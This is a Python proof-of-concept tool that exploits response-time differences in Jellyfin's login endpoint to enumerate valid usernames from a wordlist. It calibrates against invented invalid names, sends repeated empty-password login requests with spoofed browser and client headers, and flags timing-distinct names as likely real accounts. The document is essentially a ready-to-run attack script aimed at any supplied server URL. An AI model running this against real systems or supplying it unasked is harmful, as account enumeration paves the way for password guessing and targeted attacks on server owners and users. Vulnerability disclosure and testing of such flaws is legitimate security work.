## Username Enumeration
##
## When attempting a login from the main login page, response times are meaningfully different depending on if a 
## given username is valid or not, and can therefore be used to enumerate usernames based on wordlists.
##
## In my own testing:
##
## Local Jellyfin host: Invalid/Non-existent username yields a ~3ms response time, Valid/Existing username yields a ~85ms response time
## Remote Jellyfin host: Invalid/Non-existent username yields a ~23ms response time, Valid/Existing username yields a ~250ms response time
##
##
## This PoC will attempt a few likely invalid usernames to get a baseline median response time to compare against the response times from a given list of candidate usernames for enumeration
##
##
## Note: If by some miracle one of the baseline invalid usernames IS actually a valid username on the target, the statistics will be thrown off and you likely won't be able to tell without prior knowledge of the valid users

import aiohttp
import asyncio
import time
import statistics
import random
import argparse


## Get CLI arguments and flags
parser = argparse.ArgumentParser(description="Jell-Enumerator")
parser.add_argument("-w", "--wordlist", required=True, help="Path to the username wordlist (single username per line)")
parser.add_argument("-u", "--url", required=True, help="Base URL of the host (e.g https://jellyfin.com or http://192.168.0.100:8096 - Make sure to include schema (and port if applicable)")
parser.add_argument("-v", "--verbose", required=False, help="Verbose mode", action="store_true")
args = parser.parse_args()

base_url = args.url
print(f"Testing against {base_url}...\n")


if args.verbose:
    VERBOSE = True
else:
    VERBOSE = False

SAMPLES_PER_USERNAME = 5 # Determines how many requests are sent per username to determine a median

BASELINE_USERNAMES = [ # This is needed to determine a baseline response time before we can infer valid usernames
    "blahblahblahblah",
    "randomusernameaaaaaa",
    "akwuhekawbeakbsdasdsssssss",
    "thisusernameisnotavalidusername",
    "thisuserdoesnotexist",
    "nouserwouldeverbenamedthis",
]

# Import provided wordlist as CANDIDATE_USERNAMES
with open(args.wordlist, "r", encoding="utf-8") as f:
    CANDIDATE_USERNAMES = [line.strip() for line in f if line.strip()]


async def measure_once(session, base_url, username): # Measures response time for one request with a given username
    if VERBOSE:
        print(f"Measuring a response time for '{username}'...")
    payload = {
        "Username": username,
        "Pw": ""
    }

    start = time.perf_counter()
    async with session.post(
        f"{base_url}/Users/authenticatebyname",
        json=payload
    ):
        pass
    result = (time.perf_counter() - start) * 1000
    if VERBOSE:
        print(f"Response time: {result}")
    return result


async def measure_username(session, base_url, username, samples): # Measures the timing for a given username multiple times and returns all response times, this smooths out network noise or jitter
    timings = []
    for _ in range(samples):
        t = await measure_once(session, base_url, username)
        timings.append(t)
    if VERBOSE:
        print(f"Timings for username '{username}': {timings}")
    return timings


def summarize(samples): # Return mean, median and standard deviation based on response time samples. Used both for likely-invalid and candidate usernames
    return {
        "mean": statistics.mean(samples),
        "median": statistics.median(samples),
        "stdev": statistics.stdev(samples) if len(samples) > 1 else 0,
    }


async def main():

    headers = { # Headers are applied to all requests
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0", # Taken from my own Firefox User Agent, likely doesn't matter what it is in practice
        "Accept": "application/json",
        "Accept-Language": "en-US,en;q=0.5",
        "Content-Type": "application/json",
        "Origin": base_url,
        "Connection": "keep-alive",
        "Priority": "u=0",
        "Authorization": (     # Important to note that this Authorization header does not need to be populated with valid parameters for this PoC to work, it just needs to exist and be sent
            'MediaBrowser Client="Jellyfin Web", '
            'Device="Firefox", '
            'DeviceId="PoCTimingTest", '
            'Version="anyversion"'
        ),
    }

    async with aiohttp.ClientSession(headers=headers) as session:

        # First stage - Calibrate baseline based on likely invalid usernames
        baseline_samples = []
        if VERBOSE:
            print("Getting baseline response time...")
        for u in BASELINE_USERNAMES:
            timings = await measure_username(
                session, base_url, u, SAMPLES_PER_USERNAME
            )
            baseline_samples.extend(timings)

        baseline = summarize(baseline_samples)

        threshold = baseline["median"] + 3 * baseline["stdev"]

        # Second stage - Attempt login with candidate usernames and measure response times
        results = []
        random.shuffle(CANDIDATE_USERNAMES) # This avoids order bias but it doesn't matter too much I wouldn't think

        for username in CANDIDATE_USERNAMES:
            timings = await measure_username(
                session, base_url, username, SAMPLES_PER_USERNAME
            )
            stats = summarize(timings)

            timing_distinct = stats["median"] > threshold

            status = "TIMING‑DISTINCT" if timing_distinct else "baseline‑like"

            result = [
                f"{username}",
                f"{stats['median']}ms",
                f"{stats['stdev']}ms",
                f"{status}"
            ]
            results.append(result)
        
        if VERBOSE:
            print("\n=== Baseline response times ===")
            print(f"Median Response time: {baseline['median']:.2f} ms")
            print(f"StdDev: {baseline['stdev']:.2f} ms")
            print(f"Threshold (median + 3σ): {threshold:.2f} ms\n")
        
        print("\n=== Candidate Results ===\n")
        print("Likely Usernames:")
        for result in results:
            username, median, stdev, status = result
            if status == "TIMING‑DISTINCT":
                print(f"{username} - Standard Deviation: {stdev}")


if __name__ == "__main__":
    asyncio.run(main())
